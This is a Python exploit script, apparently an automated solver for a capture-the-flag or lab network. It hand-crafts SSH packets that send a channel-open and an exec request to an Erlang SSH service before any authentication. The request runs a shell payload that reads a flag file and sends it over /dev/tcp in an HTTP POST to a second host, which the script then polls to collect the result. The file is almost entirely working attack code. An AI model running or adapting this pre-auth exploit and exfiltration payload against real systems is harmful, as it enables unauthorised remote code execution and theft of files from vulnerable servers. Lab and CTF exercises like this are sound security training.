import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_erlang():
    nonce = "N" + uuid.uuid4().hex[:10]
    shell = ("bash -c 'F=$(cat /answers/flag61); exec 3<>/dev/tcp/l7-hmi/8000; "
             "printf \"POST /collect?nonce=%s HTTP/1.0\\r\\nHost: l7-hmi\\r\\n"
             "Content-Length: %%d\\r\\n\\r\\n%%s\" ${#F} $F >&3'" % nonce)
    erlang_str = shell.replace("\\", "\\\\").replace('"', '\\"')
    cmd = 'os:cmd("%s").' % erlang_str
    s = connect_chain(7, "l7-erlang", 2222)
    s.settimeout(2)
    try:
        s.recv(200)
    except OSError:
        pass
    cookie = b"\0" * 16
    def nl(items):
        return ssh_string(",".join(items).encode())
    kex = (b"\x14" + cookie +
           nl(["curve25519-sha256", "ecdh-sha2-nistp256",
               "diffie-hellman-group-exchange-sha256",
               "diffie-hellman-group14-sha256"]) +
           nl(["rsa-sha2-256", "rsa-sha2-512"]) +
           nl(["aes128-ctr"]) * 2 + nl(["hmac-sha1"]) * 2 +
           nl(["none"]) * 2 + nl([]) * 2 + b"\x00" + struct.pack(">I", 0))
    chan = (b"\x5a" + ssh_string(b"session") + struct.pack(">I", 0) +
            struct.pack(">I", 0x78000) + struct.pack(">I", 0x20000))
    req = (b"\x62" + struct.pack(">I", 0) + ssh_string(b"exec") + b"\x01" +
           ssh_string(cmd.encode()))
    s.sendall(b"SSH-2.0-OpenSSH_9.0\r\n")
    time.sleep(0.2)
    s.sendall(ssh_packet(kex))
    time.sleep(0.2)
    recv_all(s, 0.4)
    s.sendall(ssh_packet(chan))
    time.sleep(0.2)
    recv_all(s, 0.4)
    s.sendall(ssh_packet(req))
    time.sleep(0.5)
    s.close()
    for _ in range(10):
        st, r = gw_call(7, "l7-hmi", 8000, "/collect?nonce=" + nonce)
        f = find_flag(r)
        if f:
            return f
        time.sleep(0.5)
    return None


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 7 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(7, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(7, m["svc"]))
    if not C.TOKENS.get(8):
        C.reveal_for(7, *C.REVEAL_OF[7])
    f = solve_erlang()
    if f:
        C.RESULTS["flag61"] = f
